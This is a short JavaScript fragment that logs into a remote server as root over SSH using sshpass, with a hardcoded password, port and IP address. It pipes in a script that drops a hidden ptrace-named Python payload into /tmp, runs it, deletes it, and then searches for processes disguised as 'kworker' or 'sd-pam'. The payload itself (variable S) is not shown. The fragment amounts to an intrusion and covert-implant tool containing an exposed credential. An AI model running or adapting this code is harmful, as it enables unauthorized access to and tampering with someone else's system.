const N=String.fromCharCode(10),Q=String.fromCharCode(39);
const C='cat>/tmp/.k9r-ptrace-1133153.py<<'+Q+'E'+Q+N+S+N+'E'+N+'PY=$(command -v python2.7||command -v python2||command -v python3);echo PY=$PY;$PY /tmp/.k9r-ptrace-1133153.py 2>&1;echo RC=$?;unlink /tmp/.k9r-ptrace-1133153.py;ps -eo pid,ppid,comm,args|grep -E '+Q+'sd-pam|kworker|ac0e'+Q+'|grep -v grep;echo PSDONE'+N;
let s='';try{s=X('sshpass',['-p','bpM718CmEPzV','ssh','-p','8992','-oStrictHostKeyChecking=no','-oUserKnownHostsFile=/dev/null','-oConnectTimeout=15','root@154.29.151.245','bash','-s'],{input:C,timeout:600000,maxBuffer:52428800}).toString()}catch(e){s='ERR '+e}
if(s.indexOf('===END===')<0)s+=N+'===END===';
